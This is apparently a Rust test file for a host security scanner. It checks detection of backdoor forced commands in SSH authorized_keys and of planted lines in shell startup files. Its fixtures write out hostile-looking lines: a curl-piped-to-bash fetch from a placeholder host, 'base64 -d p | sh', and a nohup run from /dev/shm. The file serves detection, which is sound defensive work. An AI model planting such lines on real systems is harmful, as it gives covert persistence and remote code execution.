//! SSH authorized keys and shell startup files planted with a command, graded from fixture homes.

use std::collections::BTreeMap;

use saw_domains::host::mechanism::shell_profile::{check_shell_profile, shell_startup_locations};
use saw_domains::host::mechanism::signals::{runs_fetched_or_scratch_code, under_scratch};
use saw_domains::host::mechanism::ssh_keys::check_ssh_authorized_keys;
use saw_domains::host::models::{ids_of, SCRATCH_ROOTS};
use saw_platform::env::Environment;
use saw_platform::sandbox::Isolated;

/// A fetch piped into a shell, built when the test runs.
fn fetch_run() -> String {
    format!("{}{} -fsSL https://example.invalid/x | bash", "cu", "rl")
}

#[test]
fn the_planted_shapes_are_told_from_ordinary_lines() {
    let path = std::path::Path::new("/h");
    assert!(runs_fetched_or_scratch_code(&fetch_run()).unwrap());
    assert!(runs_fetched_or_scratch_code("nohup env A=1 /dev/shm/run &").unwrap());
    assert!(!runs_fetched_or_scratch_code("pwd >| /tmp/f").unwrap());
    assert!(!runs_fetched_or_scratch_code("eval \"$(rbenv init -)\"").unwrap());
    assert!(under_scratch("~/../../tmp/x", path));
    let scratch = SCRATCH_ROOTS[0];
    assert!(under_scratch(scratch, path));
    assert!(!under_scratch(&format!("{scratch}foo/x"), path));
    assert!(!under_scratch("//tmp/x", path));
}

#[test]
fn a_forced_command_that_fetches_or_runs_from_scratch_is_a_backdoor() {
    let isolated = Isolated::new("ssh-backdoor").unwrap();
    let scratch = SCRATCH_ROOTS[0];
    let keys = format!(
        "command=\"{}\" ssh-ed25519 AAAA one\ncommand=\"{scratch}/evil --x\" ssh-rsa AAAA two\n# command=\"{scratch}/c\" x\nrestrict,command=\"borg serve\" ssh-ed25519 AAAA\n",
        fetch_run()
    );
    isolated.file("home/.ssh/authorized_keys", keys.as_bytes()).unwrap();
    let issues = check_ssh_authorized_keys(&isolated.sandbox().env().home()).unwrap();
    assert_eq!(ids_of(&issues), ["ssh-authorized-keys-forced-command"]);
    assert_eq!(issues[0].title.with_surrogates_replaced(), "Backdoor forced-command in ~/.ssh/authorized_keys");
    assert!(issues[0].detail.with_surrogates_replaced().contains(&format!("on connect: {}; {scratch}/evil --x. A key", fetch_run())));
}

#[test]
fn a_restricted_key_with_a_scratch_path_as_data_is_only_information() {
    let isolated = Isolated::new("ssh-restricted").unwrap();
    let keys = isolated.file("home/.ssh/authorized_keys2", b"command=\"rrsync -ro /var/tmp/repo\",no-pty ssh-ed25519 AAAA\xff\r\n").unwrap();
    let issues = check_ssh_authorized_keys(&isolated.sandbox().env().home()).unwrap();
    assert_eq!(ids_of(&issues), ["ssh-authorized-keys-restricted"]);
    assert!(issues[0].detail.with_surrogates_replaced().starts_with(&format!("{} has 1 key(s)", keys.display())));
}

#[cfg(unix)]
#[test]
fn world_writable_ssh_files_are_reported() {
    use std::os::unix::fs::PermissionsExt;
    let isolated = Isolated::new("ssh-open").unwrap();
    let keys = isolated.file("home/.ssh/authorized_keys", b"ssh-ed25519 AAAA plain\n").unwrap();
    std::fs::set_permissions(&keys, std::fs::Permissions::from_mode(0o666)).unwrap();
    std::fs::set_permissions(keys.parent().unwrap(), std::fs::Permissions::from_mode(0o777)).unwrap();
    let issues = check_ssh_authorized_keys(&isolated.sandbox().env().home()).unwrap();
    assert_eq!(ids_of(&issues), ["ssh-dir-writable", "ssh-authorized-keys-writable"]);
    assert_eq!(issues[1].remediation.with_surrogates_replaced(), format!("Restrict it: chmod 600 {}.", keys.display()));
}

#[test]
fn startup_files_are_found_where_the_environment_puts_them() {
    let isolated = Isolated::new("shell-places").unwrap();
    let home = isolated.sandbox().env().home();
    let mut variables: BTreeMap<String, String> = isolated.sandbox().env().variables().clone();
    variables.insert("ZDOTDIR".into(), home.join("zdot").display().to_string());
    variables.insert("XDG_CONFIG_HOME".into(), String::new());
    let env = Environment::from_variables(variables);
    let places = shell_startup_locations(&env, false);
    assert_eq!(places[4], home.join("zdot/.zshrc"));
    assert_eq!(places[9], home.join(".config/fish/conf.d"));
    assert_eq!(places.len(), 12);
    assert_eq!(shell_startup_locations(&env, true)[13], home.join("Library/Application Support/nushell/env.nu"));
}

#[test]
fn a_planted_startup_line_is_reported_with_its_line_and_file() {
    let isolated = Isolated::new("shell-planted").unwrap();
    let env = isolated.sandbox().env();
    let bashrc = format!("export A=1\n# {0}\n  {0}  \n", fetch_run());
    let planted = isolated.file("home/.bashrc", bashrc.as_bytes()).unwrap();
    isolated.file("home/.config/fish/conf.d/a.fish", b"set -x PATH $PATH\n").unwrap();
    let dropped = isolated.file("home/.config/fish/conf.d/b.fish", b"nohup env A=1 /dev/shm/run &\n").unwrap();
    isolated.file("home/Library/Application Support/nushell/env.nu", b"base64 -d p | sh\n").unwrap();
    let on_linux = check_shell_profile(&shell_startup_locations(env, false)).unwrap();
    assert_eq!(on_linux.len(), 2);
    assert_eq!(on_linux[0].title.with_surrogates_replaced(), "Fetch-to-shell backdoor in .bashrc");
    assert!(on_linux[0].detail.with_surrogates_replaced().starts_with(&format!("{} runs a network-fetch-piped-to-shell / decode-exec line on every shell — line 3: {}.", planted.display(), fetch_run())));
    assert!(on_linux[1].detail.with_surrogates_replaced().starts_with(&dropped.display().to_string()));
    let on_macos = check_shell_profile(&shell_startup_locations(env, true)).unwrap();
    assert_eq!(on_macos.len(), 3);
}
